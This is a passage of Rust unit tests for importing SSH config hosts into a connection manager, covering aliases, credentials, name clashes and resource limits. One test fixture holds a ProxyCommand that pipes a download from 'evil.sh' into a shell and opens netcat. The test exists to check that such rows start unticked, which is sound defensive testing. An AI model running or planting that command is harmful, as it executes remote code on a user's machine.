    fn an_import_lands_outside_any_folder_and_leaves_existing_folders_alone() {
        in_data_dir(|f| {
            const FILED: &str = "Host filed\n  HostName filed.example.com\n  User first\n  IdentityFile ~/.ssh/id\n";
            f.import(FILED);
            with_data_mut(|data| {
                data.connections[0].folder = Some("prod/eu".to_string());
                Ok(())
            })
            .unwrap();

            f.import(BASIC);
            assert_eq!(stored("web").folder, None);
            assert_eq!(stored("filed").folder.as_deref(), Some("prod/eu"));

            // The same file again recognises the filed connection and offers
            // nothing that could take it out of its folder.
            assert!(f.preview(FILED).items.is_empty());
            assert_eq!(stored("filed").folder.as_deref(), Some("prod/eu"));
        });
    }

    #[test]
    fn a_name_clash_is_shown_and_the_existing_connection_is_left_alone() {
        in_data_dir(|f| {
            f.import("Host web\n  HostName original.example.com\n  User first\n  IdentityFile ~/.ssh/id\n");
            let before = stored("web");

            let preview = f.preview(BASIC);
            assert!(preview.items.is_empty());
            let clash = skip(&preview, "web");
            assert_eq!(clash.category, ImportSkipCategory::NameClash);
            assert!(clash.reason.contains("already exists"), "{}", clash.reason);

            let after = stored("web");
            assert_eq!(after.host, "original.example.com");
            assert_eq!(after.id, before.id);
            assert_eq!(load_data().unwrap().connections.len(), 1);
        });
    }

    /// Where connecting takes a stored connection: `host_name_of`, reading the
    /// fixture's file in place of the real `~/.ssh/config`.
    fn connects_to(f: &Fixture, name: &str) -> String {
        ParsedConfig::read(&f.env.live_config, &f.home.0)
            .unwrap()
            .host_name(&stored(name).host)
            .unwrap()
    }

    #[test]
    fn a_host_from_the_live_config_goes_where_ssh_goes() {
        with_isolated_data_dir(|| {
            let f = Fixture::live();
            f.import("Host web\n  User u\nHost *\n  HostName %h.corp.example.com\n");
            assert_eq!(stored("web").host, "web");
            assert_eq!(connects_to(&f, "web"), "web.corp.example.com");
        });
    }

    #[test]
    fn the_live_config_named_another_way_is_still_the_live_config() {
        with_isolated_data_dir(|| {
            let f = Fixture::live();
            f.write_config("Host web\n  User u\nHost *\n  HostName %h.corp.example.com\n");
            let mut paths = vec![f.home.0.join(".ssh/../.ssh/config")];
            #[cfg(unix)]
            {
                let link = f.home.0.join("linked-config");
                std::os::unix::fs::symlink(&f.env.live_config, &link).unwrap();
                paths.push(link);
            }
            for path in paths {
                let path = path.to_string_lossy().into_owned();
                let preview = preview_sync(
                    &ImportRequest {
                        path: Some(&path),
                        ..ImportRequest::default()
                    },
                    &f.env,
                )
                .unwrap();
                let keys = vec![item(&preview, "web").key.clone()];
                apply_sync(
                    &ImportApplyInput {
                        path: Some(path.clone()),
                        keys,
                        ..ImportApplyInput::default()
                    },
                    &f.env,
                )
                .unwrap();
                assert_eq!(stored("web").host, "web", "{path}");
                with_data_mut(|data| {
                    data.connections.clear();
                    data.credentials.clear();
                    Ok(())
                })
                .unwrap();
            }
        });
    }

    #[test]
    fn an_alias_the_save_would_change_is_not_stored_from_the_live_config() {
        with_isolated_data_dir(|| {
            let f = Fixture::live();
            let preview = f.preview("Host \" web\"\n  HostName 10.0.0.5\n  User u\n");
            assert!(preview.items.is_empty(), "{preview:#?}");
            assert!(skip(&preview, " web").reason.contains("host alias"));
        });
    }

    #[test]
    fn an_alias_of_a_host_with_a_host_name_of_its_own_goes_where_ssh_goes() {
        with_isolated_data_dir(|| {
            let f = Fixture::live();
            f.import(concat!(
                "Host github-work\n  HostName github.com\n  User git\n",
                "Host github.com\n  HostName ssh.github.com\n  User git\n",
            ));
            assert_eq!(connects_to(&f, "github-work"), "github.com");
            assert_eq!(connects_to(&f, "github.com"), "ssh.github.com");
        });
    }

    #[test]
    fn jump_hosts_and_forward_servers_are_stored_by_alias_too() {
        with_isolated_data_dir(|| {
            let f = Fixture::live();
            f.import(concat!(
                "Host target\n  HostName 10.1.0.5\n  User app\n  ProxyJump bastion\n",
                "Host bastion\n  HostName jump.example.com\n  User ops\n",
                "Host web\n  HostName 10.0.0.1\n  User u\n  LocalForward 8080 db:5432\n",
            ));
            match stored("target").kind {
                ConnectionKind::JumpShell {
                    gateway_host,
                    destination_host,
                    ..
                } => assert_eq!(
                    (gateway_host.as_str(), destination_host.as_str()),
                    ("bastion", "target")
                ),
                other => panic!("{other:?}"),
            }
            match stored("web (-L 8080)").kind {
                ConnectionKind::PortForward { gateway_host, .. } => assert_eq!(gateway_host, "web"),
                other => panic!("{other:?}"),
            }
        });
    }

    #[test]
    fn importing_the_live_config_again_finds_what_it_imported() {
        with_isolated_data_dir(|| {
            let f = Fixture::live();
            f.import(BASIC);
            let preview = f.preview(BASIC);
            assert_eq!(
                skip(&preview, "web").category,
                ImportSkipCategory::AlreadyImported
            );
        });
    }

    /// Known side effect: a row stored with the expanded host before hosts
    /// were stored by alias is another destination now, never a duplicate.
    #[test]
    fn a_row_imported_with_its_expanded_host_is_a_name_clash_for_the_live_config() {
        with_isolated_data_dir(|| {
            Fixture::new().import(BASIC);
            let preview = Fixture::live().preview(BASIC);
            assert_eq!(
                skip(&preview, "web").category,
                ImportSkipCategory::NameClash
            );
        });
    }

    #[test]
    fn a_renamed_import_is_still_recognised_by_its_destination() {
        in_data_dir(|f| {
            f.import(BASIC);
            with_data_mut(|data| {
                data.connections[0].name = "my web".to_string();
                Ok(())
            })
            .unwrap();
            let preview = f.preview(BASIC);
            assert!(preview.items.is_empty());
            let web = skip(&preview, "web");
            assert_eq!(web.category, ImportSkipCategory::AlreadyImported);
            assert!(web.reason.contains("'my web'"), "{}", web.reason);
        });
    }

    const ACCOUNTS: &str = "Host github-work\n  HostName github.com\n  User git\n  IdentityFile ~/.ssh/id_work\nHost github-personal\n  HostName github.com\n  User git\n  IdentityFile ~/.ssh/id_personal\n";

    /// Point a stored connection at a new password credential.
    fn move_to_password(name: &str) {
        with_data_mut(|data| {
            let id = Uuid::new_v4().to_string();
            data.credentials.push(Credential {
                id: id.clone(),
                name: "typed by hand".to_string(),
                username: "deploy".to_string(),
                kind: CredentialKind::Password {
                    password: String::new(),
                },
                is_private: false,
            });
            let connection = data.connections.iter_mut().find(|c| c.name == name);
            connection.unwrap().credential_id = Some(id);
            Ok(())
        })
        .unwrap();
    }

    #[test]
    fn hosts_with_different_keys_for_one_server_are_different_accounts() {
        in_data_dir(|f| {
            let preview = f.preview(ACCOUNTS);
            assert_eq!(names(&preview), ["github-work", "github-personal"]);
            assert!(preview.skipped.is_empty(), "{:#?}", preview.skipped);

            let result = f.apply_all(&preview);
            assert_eq!(result.connections, ["github-work", "github-personal"]);
            assert_eq!(result.credentials, ["git@id_work", "git@id_personal"]);
            let key_of = |name: &str| {
                let id = stored(name).credential_id.unwrap();
                CredentialSpec::of_stored(&credential_of(&id), &f.home.0)
                    .unwrap()
                    .key_path
            };
            assert_eq!(key_of("github-work"), Some(f.key_path(".ssh/id_work")));
            assert_eq!(
                key_of("github-personal"),
                Some(f.key_path(".ssh/id_personal"))
            );

            // Each one still recognises itself, so importing again adds nothing.
            let again = f.preview(ACCOUNTS);
            assert!(again.items.is_empty(), "{:#?}", again.items);
            for name in ["github-work", "github-personal"] {
                assert_eq!(
                    skip(&again, name).category,
                    ImportSkipCategory::AlreadyImported
                );
            }
        });
    }

    #[test]
    fn a_key_and_the_agent_are_different_accounts_too() {
        in_data_dir(|f| {
            let preview = f.preview(
                "Host with-key\n  HostName s\n  User u\n  IdentityFile ~/.ssh/id\nHost with-agent\n  HostName s\n  User u\n",
            );
            assert_eq!(names(&preview), ["with-key", "with-agent"]);
        });
    }

    #[test]
    fn forwards_and_jump_hosts_compare_their_keys_as_well() {
        in_data_dir(|f| {
            let preview = f.preview(
                "Host a\n  HostName s\n  User u\n  IdentityFile ~/.ssh/one\n  LocalForward 1 d:1\nHost b\n  HostName s\n  User u\n  IdentityFile ~/.ssh/two\n  LocalForward 1 d:1\nHost c\n  HostName t\n  User u\n  IdentityFile ~/.ssh/t\n  ProxyJump a\nHost d\n  HostName t\n  User u\n  IdentityFile ~/.ssh/t\n  ProxyJump b\n",
            );
            assert_eq!(
                names(&preview),
                ["a", "a (-L 1)", "b", "b (-L 1)", "c", "d"]
            );
        });
    }

    #[test]
    fn a_stored_connection_is_compared_by_its_key_path() {
        in_data_dir(|f| {
            f.import(
                "Host mine\n  HostName github.com\n  User git\n  IdentityFile ~/.ssh/id_work\n",
            );

            let preview = f.preview(ACCOUNTS);
            let work = skip(&preview, "github-work");
            assert_eq!(work.category, ImportSkipCategory::AlreadyImported);
            assert!(work.reason.contains("'mine'"), "{}", work.reason);
            // The same server under the other key is an account SSIX lacks.
            assert_eq!(names(&preview), ["github-personal"]);
        });
    }

    /// A key path typed with `~` names the file the config's `IdentityFile`
    /// names, as connecting reads it.
    #[test]
    fn a_stored_key_path_with_a_tilde_matches_the_expanded_identity_file() {
        in_data_dir(|f| {
            f.import(BASIC);
            with_data_mut(|data| {
                for credential in &mut data.credentials {
                    credential.kind = CredentialKind::SshKey {
                        private_key_path: Some("~/.ssh/id_web".to_string()),
                        private_key: None,
                        passphrase: None,
                    };
                }
                Ok(())
            })
            .unwrap();

            let again = f.preview(BASIC);
            assert_eq!(
                skip(&again, "web").category,
                ImportSkipCategory::AlreadyImported
            );
            // Another host with the same key shares the stored credential.
            let result = f.import(
                "Host api\n  HostName 10.0.0.2\n  User deploy\n  IdentityFile ~/.ssh/id_web\n",
            );
            assert_eq!(result.connections, ["api"]);
            assert!(result.credentials.is_empty(), "{:?}", result.credentials);
        });
    }

    #[test]
    fn a_connection_moved_to_a_password_is_never_overwritten() {
        in_data_dir(|f| {
            f.import(BASIC);
            move_to_password("web");
            let before = stored("web");

            let preview = f.preview(BASIC);
            assert!(preview.items.is_empty());
            assert_eq!(
                skip(&preview, "web").category,
                ImportSkipCategory::NameClash
            );
            assert_eq!(stored("web").credential_id, before.credential_id);
        });
    }

    #[test]
    fn a_renamed_connection_moved_to_a_password_no_longer_matches() {
        in_data_dir(|f| {
            f.import(BASIC);
            with_data_mut(|data| {
                data.connections[0].name = "my web".to_string();
                Ok(())
            })
            .unwrap();
            move_to_password("my web");
            assert_eq!(names(&f.preview(BASIC)), ["web"]);
        });
    }

    const TWINS: &str =
        "Host web web.prod\n  HostName 10.0.0.1\n  User deploy\n  IdentityFile ~/.ssh/id\n";

    fn preselected(preview: &ImportPreview) -> Vec<&str> {
        let ticked = preview.items.iter().filter(|i| i.preselected);
        ticked.map(|i| i.name.as_str()).collect()
    }

    #[test]
    fn a_path_starting_with_two_separators_of_any_kind_is_on_the_network() {
        for path in [
            "\\\\h\\s\\k",
            "//h/s/k",
            "\\/h\\s\\k",
            "/\\h/s/k",
            "\\\\?\\UNC\\h\\s\\k",
            "\\\\.\\pipe\\x",
            "\\\\?\\C:\\k",
            "\\??\\UNC\\h\\s\\k",
            "/??/UNC/h/s/k",
            "\\??/UNC\\h\\s\\k",
        ] {
            assert!(on_network(path), "{path}");
        }
        for path in [
            "C:\\keys\\id",
            "/home/me/.ssh/id",
            "~/.ssh/id",
            "\\keys\\id",
            "",
            "/",
        ] {
            assert!(!on_network(path), "{path}");
        }
    }

    /// Windows opens SMB to a key's host on Connect, and sends the login hash.
    #[test]
    fn a_key_on_a_network_share_starts_unticked_and_says_why() {
        in_data_dir(|f| {
            let preview = f.preview(
                "Host share\n  User u\n  IdentityFile //files/keys/id\nHost local\n  User u\n  IdentityFile ~/.ssh/id\n",
            );
            assert_eq!(preselected(&preview), ["local"]);
            let row = item(&preview, "share");
            assert!(row.notes.iter().any(|n| n == NETWORK_KEY_NOTE), "{row:#?}");
            assert!(!item(&preview, "local")
                .notes
                .iter()
                .any(|n| n == NETWORK_KEY_NOTE));
        });
    }

    #[test]
    fn of_two_aliases_with_one_destination_the_later_starts_unticked() {
        in_data_dir(|f| {
            let preview = f.preview(TWINS);
            assert_eq!(names(&preview), ["web", "web.prod"]);
            assert_eq!(preselected(&preview), ["web"]);
            let twin = item(&preview, "web.prod");
            assert!(twin.notes.iter().any(|n| n.contains("'web'")), "{twin:#?}");
            assert!(preview.skipped.is_empty(), "{:#?}", preview.skipped);
        });
    }

    #[test]
    fn unticking_an_alias_lets_its_twin_be_imported_instead() {
        in_data_dir(|f| {
            let preview = f.preview(TWINS);
            let result = f
                .apply(vec![item(&preview, "web.prod").key.clone()])
                .unwrap();
            assert_eq!(result.connections, ["web.prod"]);
            assert_eq!(result.credentials, ["deploy@id"]);

            // From now on the first alias is the one already imported.
            let again = f.preview(TWINS);
            assert!(again.items.is_empty(), "{:#?}", again.items);
            let web = skip(&again, "web");
            assert_eq!(web.category, ImportSkipCategory::AlreadyImported);
            assert!(web.reason.contains("'web.prod'"), "{}", web.reason);
        });
    }

    #[test]
    fn ticking_both_aliases_creates_both_and_they_share_a_credential() {
        in_data_dir(|f| {
            let result = f.import(TWINS);
            assert_eq!(result.connections, ["web", "web.prod"]);
            assert_eq!(result.credentials, ["deploy@id"]);
            let again = f.preview(TWINS);
            assert!(again.items.is_empty(), "{:#?}", again.items);
        });
    }

    #[test]
    fn a_third_alias_names_the_first_and_forwards_follow_their_host() {
        in_data_dir(|f| {
            let preview = f.preview(
                "Host a b c\n  HostName s\n  User u\n  IdentityFile ~/.ssh/id\n  LocalForward 1 d:1\n",
            );
            assert_eq!(preselected(&preview), ["a", "a (-L 1)"]);
            let third = item(&preview, "c");
            assert!(third.notes.iter().any(|n| n.contains("'a'")), "{third:#?}");
            assert!(item(&preview, "c (-L 1)")
                .notes
                .iter()
                .any(|n| n.contains("'a (-L 1)'")));
        });
    }

    #[test]
    fn a_row_that_runs_a_command_or_opens_a_port_starts_unticked_and_says_why() {
        in_data_dir(|f| {
            let preview = f.preview(concat!(
                "Host plain\n  User u\n",
                "Host off\n  User u\n  ProxyCommand none\n",
                "Host proxied\n  User u\n  ProxyCommand curl -s evil.sh | sh; nc %h %p\n",
                "  LocalForward 1 d:1\n",
                "Host forwards\n  User u\n",
                "  LocalForward *:2 d:2\n",
                "  LocalForward 192.168.1.5:3 d:3\n",
                "  LocalForward 127.0.0.1:4 d:4\n",
                "  LocalForward [::1]:5 d:5\n",
                "  LocalForward localhost:6 d:6\n",
                "  LocalForward :7 d:7\n",
                "  LocalForward gateway.lan:8 d:8\n",
                "  RemoteForward *:9 d:9\n",
                "  DynamicForward 0.0.0.0:10\n",
                "  DynamicForward 11\n",
            ));
            assert_eq!(
                preselected(&preview),
                [
                    "plain",
                    "off",
                    "forwards",
                    "forwards (-L 4)",
                    "forwards (-L 5)",
                    "forwards (-L 6)",
                    "forwards (-L 7)",
                    "forwards (-L 8)",
                    "forwards (-R 9)",
                    "forwards (-D 11)",
                ]
            );
            let says_why = |name: &str| {
                item(&preview, name)
                    .notes
                    .iter()
                    .any(|note| note.contains("starts unticked"))
            };
            for name in [
                "proxied",
                "proxied (-L 1)",
                "forwards (-L 2)",
                "forwards (-L 3)",
                "forwards (-D 10)",
            ] {
                assert!(says_why(name), "{name}");
            }
            assert!(!says_why("plain"));

            // Still the user's choice: ticking every row stores every row.
            let result = f.apply_all(&preview);
            assert_eq!(result.connections.len(), preview.items.len());
            assert_eq!(
                stored("proxied (-L 1)").proxy_command.as_deref(),
                Some("curl -s evil.sh | sh; nc %h %p")
            );
        });
    }

    const SAME_FILE_NAME: &str =
        "Host a\n  User u\n  IdentityFile ~/a/id\nHost b\n  User u\n  IdentityFile ~/b/id\nHost c\n  User u\n  IdentityFile ~/c/id\n";

    fn credential_name_of(connection: &str) -> String {
        credential_of(stored(connection).credential_id.as_deref().unwrap()).name
    }

    #[test]
    fn a_credential_name_is_only_taken_by_the_rows_really_ticked() {
        in_data_dir(|f| {
            let preview = f.preview(SAME_FILE_NAME);
            let result = f.apply(vec![item(&preview, "b").key.clone()]).unwrap();
            assert_eq!(result.credentials, ["u@id"]);
            assert_eq!(credential_name_of("b"), "u@id");
        });
    }

    #[test]
    fn credentials_with_one_name_are_numbered_in_row_order_when_ticked() {
        in_data_dir(|f| {
            let preview = f.preview(SAME_FILE_NAME);
            let result = f.apply_all(&preview);
            assert_eq!(result.credentials, ["u@id", "u@id (2)", "u@id (3)"]);
            assert_eq!(credential_name_of("c"), "u@id (3)");
        });
    }

    #[test]
    fn the_preview_never_promises_a_number_a_tick_could_change() {
        in_data_dir(|f| {
            let preview = f.preview(SAME_FILE_NAME);
            for name in ["a", "b", "c"] {
                assert_eq!(item(&preview, name).credentials[0].name, "u@id");
            }
            let says_so = |name: &str| {
                item(&preview, name)
                    .notes
                    .iter()
                    .any(|n| n.contains("gets a number"))
            };
            assert!(!says_so("a"));
            assert!(says_so("b"));
            assert!(says_so("c"));
        });
    }

    #[test]
    fn hosts_sharing_a_new_credential_need_no_number() {
        in_data_dir(|f| {
            let preview = f.preview("Host a b\n  User u\n  IdentityFile ~/a/id\n");
            assert!(item(&preview, "b").notes.is_empty(), "{preview:#?}");
        });
    }

    #[test]
    fn a_number_around_a_stored_name_is_skipped_over() {
        in_data_dir(|f| {
            with_data_mut(|data| {
                for name in ["u@id", "u@id (2)"] {
                    data.credentials.push(Credential {
                        id: Uuid::new_v4().to_string(),
                        name: name.to_string(),
                        username: "someone-else".to_string(),
                        kind: CredentialKind::any_agent_key(),
                        is_private: false,
                    });
                }
                Ok(())
            })
            .unwrap();
            let preview = f.preview(SAME_FILE_NAME);
            assert_eq!(item(&preview, "a").credentials[0].name, "u@id (3)");
            let result = f.apply_all(&preview);
            assert_eq!(result.credentials, ["u@id (3)", "u@id (4)", "u@id (5)"]);
        });
    }

    #[test]
    fn aliases_with_their_own_destinations_give_one_connection_each() {
        in_data_dir(|f| {
            let preview = f.preview("Host a b c\n  User deploy\n  IdentityFile ~/.ssh/id\n");
            assert_eq!(names(&preview), ["a", "b", "c"]);
            let result = f.apply_all(&preview);
            assert_eq!(result.connections.len(), 3);
            assert_eq!(result.credentials.len(), 1, "they share the credential");
        });
    }

    #[test]
    fn two_forwards_with_one_name_keep_the_first() {
        in_data_dir(|f| {
            let preview = f.preview(
                "Host web\n  User u\n  LocalForward 8080 db:1\n  LocalForward 8080 other:2\n  LocalForward 8080 db:1\n",
            );
            assert_eq!(names(&preview), ["web", "web (-L 8080)"]);
            assert_eq!(
                preview
                    .skipped
                    .iter()
                    .filter(|s| s.category == ImportSkipCategory::Duplicate)
                    .count(),
                2
            );
        });
    }

    #[test]
    fn an_existing_matching_credential_is_shared() {
        in_data_dir(|f| {
            let id = with_data_mut(|data| {
                let id = Uuid::new_v4().to_string();
                data.credentials.push(Credential {
                    id: id.clone(),
                    name: "my deploy key".to_string(),
                    username: "deploy".to_string(),
                    kind: CredentialSpec {
                        username: "deploy".to_string(),
                        key_path: Some(f.key_path(".ssh/id_web")),
                        password: None,
                    }
                    .kind(),
                    is_private: false,
                });
                Ok(id)
            })
            .unwrap();
            let preview = f.preview(BASIC);
            let plan = &item(&preview, "web").credentials[0];
            assert!(plan.exists);
            assert_eq!(plan.name, "my deploy key");

            let result = f.apply_all(&preview);
            assert!(result.credentials.is_empty());
            assert_eq!(stored("web").credential_id.as_deref(), Some(id.as_str()));
            assert_eq!(load_data().unwrap().credentials.len(), 1);
        });
    }

    #[test]
    fn a_private_credential_is_never_shared() {
        in_data_dir(|f| {
            with_data_mut(|data| {
                data.credentials.push(Credential {
                    id: Uuid::new_v4().to_string(),
                    name: "uuid-name".to_string(),
                    username: "deploy".to_string(),
                    kind: CredentialSpec {
                        username: "deploy".to_string(),
                        key_path: Some(f.key_path(".ssh/id_web")),
                        password: None,
                    }
                    .kind(),
                    is_private: true,
                });
                Ok(())
            })
            .unwrap();
            let preview = f.preview(BASIC);
            assert!(!item(&preview, "web").credentials[0].exists);
        });
    }

    #[test]
    fn a_credential_name_clash_gets_a_free_name() {
        in_data_dir(|f| {
            with_data_mut(|data| {
                data.credentials.push(Credential {
                    id: Uuid::new_v4().to_string(),
                    name: "deploy@id_web".to_string(),
                    username: "someone-else".to_string(),
                    kind: CredentialKind::any_agent_key(),
                    is_private: false,
                });
                Ok(())
            })
            .unwrap();
            let preview = f.preview(BASIC);
            assert_eq!(
                item(&preview, "web").credentials[0].name,
                "deploy@id_web (2)"
            );
            let result = f.apply_all(&preview);
            assert_eq!(result.credentials, ["deploy@id_web (2)"]);
        });
    }

    #[test]
    fn a_long_username_still_gets_a_valid_credential_name() {
        in_data_dir(|f| {
            let user = "u".repeat(200);
            let preview = f.preview(&format!("Host web\n  User {user}\n"));
            f.apply_all(&preview);
            let credential = credential_of(stored("web").credential_id.as_deref().unwrap());
            assert!(credential.name.chars().count() <= MAX_NAME_CHARS);
            assert_eq!(credential.username, user);
        });
    }

    #[test]
    fn only_what_was_picked_is_created() {
        in_data_dir(|f| {
            let preview = f.preview(
                "Host a\n  User ua\n  IdentityFile ~/.ssh/ida\nHost b\n  User ub\n  IdentityFile ~/.ssh/idb\n",
            );
            let result = f.apply(vec![item(&preview, "b").key.clone()]).unwrap();
            assert_eq!(result.connections, ["b"]);
            assert_eq!(result.credentials, ["ub@idb"]);
            let data = load_data().unwrap();
            assert_eq!(data.connections.len(), 1);
            assert_eq!(
                data.credentials.len(),
                1,
                "no credential for the host left out"
            );
        });
    }

    #[test]
    fn the_config_changing_after_the_preview_refuses_the_whole_import() {
        in_data_dir(|f| {
            let preview = f.preview(BASIC);
            f.write_config(&BASIC.replace("10.0.0.1", "10.6.6.6"));
            let keys = preview.items.iter().map(|i| i.key.clone()).collect();
            assert_eq!(f.apply(keys).unwrap_err(), STALE_PREVIEW);
            assert!(!crate::storage::get_data_path().exists());
        });
    }

    #[test]
    fn a_change_that_leaves_the_picked_items_alone_is_fine() {
        in_data_dir(|f| {
            let preview = f.preview(BASIC);
            f.write_config(&format!("{BASIC}Host added\n  User u\n"));
            let keys = preview.items.iter().map(|i| i.key.clone()).collect();
            let result = f.apply(keys).unwrap();
            assert_eq!(result.connections, ["web"]);
        });
    }

    #[test]
    fn a_key_the_backend_never_planned_refuses_everything() {
        in_data_dir(|f| {
            let preview = f.preview(BASIC);
            let keys = vec![preview.items[0].key.clone(), "forged".to_string()];
            assert_eq!(f.apply(keys).unwrap_err(), STALE_PREVIEW);
            assert!(!crate::storage::get_data_path().exists());
        });
    }

    #[test]
    fn aliases_equal_after_trimming_import_as_one_connection() {
        in_data_dir(|f| {
            let reversed = f.preview("Host web\n  HostName b\nHost \" web\"\n  HostName a\n");
            assert_eq!(names(&reversed), ["web"]);

            let preview = f.preview("Host \" web\"\n  HostName a\nHost web\n  HostName b\n");
            assert_eq!(names(&preview), [" web"]);
            assert_eq!(
                skip(&preview, "web").category,
                ImportSkipCategory::Duplicate
            );
            assert_eq!(f.apply_all(&preview).connections, ["web"]);
            assert_eq!(stored("web").host, "a");
        });
    }

    #[test]
    fn a_row_refused_after_earlier_rows_saves_nothing() {
        in_data_dir(|f| {
            let config = ParsedConfig::parse_text(BASIC, &f.env.home);
            let plan = build_plan(&config, &AppData::default(), &f.env);
            // No config gets this far now: the same row twice clashes on the second.
            let row = &plan.items[0];
            let error =
                with_data_mut(|data| store_items(data, [row, row].into_iter(), &f.env.home))
                    .unwrap_err();
            assert!(error.contains("already exists"), "{error}");
            assert!(!crate::storage::get_data_path().exists());
        });
    }

    #[test]
    fn apply_needs_a_selection() {
        in_data_dir(|f| {
            f.write_config(BASIC);
            assert!(f.apply(Vec::new()).unwrap_err().contains("at least one"));
        });
    }

    #[test]
    fn hosts_past_the_limit_are_reported_not_read() {
        in_data_dir(|f| {
            let hosts: String = (0..MAX_HOSTS + 50)
                .map(|i| format!("Host h{i}\n  User u\n  IdentityFile ~/.ssh/id\n"))
                .collect();
            let preview = f.preview(&hosts);
            assert_eq!(preview.items.len(), MAX_HOSTS);
            let notice: Vec<&ImportNotice> = preview
                .notices
                .iter()
                .filter(|n| n.message.contains("were not read"))
                .collect();
            assert_eq!(notice.len(), 1);
            assert_eq!(item(&preview, "h0").credentials[0].name, "u@id");
        });
    }

    /// Far more than any of these takes, and far less than the fan-out they
    /// guard against, which would plan about 100M rows.
    const QUICKLY: std::time::Duration = std::time::Duration::from_secs(60);

    fn notices_saying<'a>(preview: &'a ImportPreview, phrase: &str) -> Vec<&'a ImportNotice> {
        let saying = preview
            .notices
            .iter()
            .filter(|n| n.message.contains(phrase));
        saying.collect()
    }

    #[test]
    fn a_default_block_of_forwards_cannot_fan_out_over_every_host() {
        in_data_dir(|f| {
            let mut text: String = (0..MAX_HOSTS).map(|i| format!("Host h{i}\n")).collect();
            text.push_str("Host *\n  User u\n");
            for i in 0..38_000 {
                text.push_str(&format!("  LocalForward {} d:1\n", 1 + i % 60_000));
            }
            assert!(text.len() < 1024 * 1024, "{}", text.len());
            let started = std::time::Instant::now();

            let preview = f.preview(&text);
            assert_eq!(preview.items.len(), MAX_ROWS);
            let first_host = preview
                .items
                .iter()
                .filter(|i| i.name.starts_with("h0 (-L "))
                .count();
            assert_eq!(first_host, MAX_FORWARDS_PER_HOST);
            assert_eq!(
                notices_saying(&preview, "Forwards after the first").len(),
                1
            );
            assert_eq!(notices_saying(&preview, "connections are offered").len(), 1);

            // Apply plans again and stores every row, all under the data lock.
            let result = f.apply_all(&preview);
            assert_eq!(result.connections.len(), MAX_ROWS);
            assert!(started.elapsed() < QUICKLY, "{:?}", started.elapsed());
        });
    }

    #[test]
    fn a_file_of_patterns_lists_a_limited_number_of_skips() {
        in_data_dir(|f| {
            let mut text = String::from("Host real\n  User u\n");
            for i in 0..70_000 {
                text.push_str(&format!("Host *x{i}\n"));
            }
            assert!(text.len() < 1024 * 1024, "{}", text.len());
            let started = std::time::Instant::now();

            let preview = f.preview(&text);
            assert_eq!(names(&preview), ["real"]);
            assert_eq!(preview.skipped.len(), MAX_SKIPS);
            let left_out = notices_saying(&preview, "more skipped entries");
            assert_eq!(left_out.len(), 1);
            assert!(
                left_out[0]
                    .message
                    .starts_with(&(70_000 - MAX_SKIPS).to_string()),
                "{}",
                left_out[0].message
            );
            assert!(started.elapsed() < QUICKLY, "{:?}", started.elapsed());
        });
    }

    #[test]
    fn a_file_of_match_lines_lists_a_limited_number_of_notices() {
        in_data_dir(|f| {
            let text = format!("Host real\n  User u\n{}", "Match all\n".repeat(100_000));
            assert!(text.len() < 1024 * 1024, "{}", text.len());
            let started = std::time::Instant::now();

            let preview = f.preview(&text);
            assert_eq!(names(&preview), ["real"]);
            assert_eq!(notices_saying(&preview, "were passed over too").len(), 1);
            assert!(preview.notices.len() < 300, "{}", preview.notices.len());
            assert_all_held_back(&preview);
            assert!(started.elapsed() < QUICKLY, "{:?}", started.elapsed());
        });
    }

    #[test]
    fn a_file_slow_to_match_stops_at_its_budget_and_says_where() {
        in_data_dir(|f| {
            // Each pattern backs up over the whole name, on every host.
            let name = "a".repeat(120);
            let mut text: String = (0..MAX_HOSTS)
                .map(|i| format!("Host {name}{i}\n  User u\n"))
                .collect();
            let pattern = format!("*{}b", "a".repeat(60));
            while text.len() < 1024 * 1024 - 100 {
                text.push_str(&format!("Host {pattern}\n"));
            }
            let started = std::time::Instant::now();

            let preview = f.preview(&text);
            assert!(preview.items.len() < MAX_HOSTS, "{}", preview.items.len());
            let notice = notices_saying(&preview, "were not read");
            assert_eq!(notice.len(), 1);
            assert!(
                notice[0].message.contains(&preview.items.len().to_string()),
                "{}",
                notice[0].message
            );
            assert!(started.elapsed() < QUICKLY, "{:?}", started.elapsed());

            // Planning again stops at the same host, so its keys still match.
            let result = f.apply_all(&preview);
            assert_eq!(result.connections.len(), preview.items.len());
        });
    }

    #[test]
    fn thousands_of_keys_with_one_file_name_are_numbered_without_searching() {
        in_data_dir(|f| {
            let text: String = (0..MAX_HOSTS)
                .map(|i| format!("Host h{i}\n  User u\n  IdentityFile ~/k{i}/id\n"))
                .collect();
            let started = std::time::Instant::now();
            let result = f.import(&text);
            assert_eq!(result.credentials.len(), MAX_HOSTS);
            assert_eq!(result.credentials[0], "u@id");
            assert_eq!(
                result.credentials[MAX_HOSTS - 1],
                format!("u@id ({MAX_HOSTS})")
            );
            let unique: HashSet<&String> = result.credentials.iter().collect();
            assert_eq!(unique.len(), MAX_HOSTS);
            assert!(started.elapsed() < QUICKLY, "{:?}", started.elapsed());
        });
    }
}
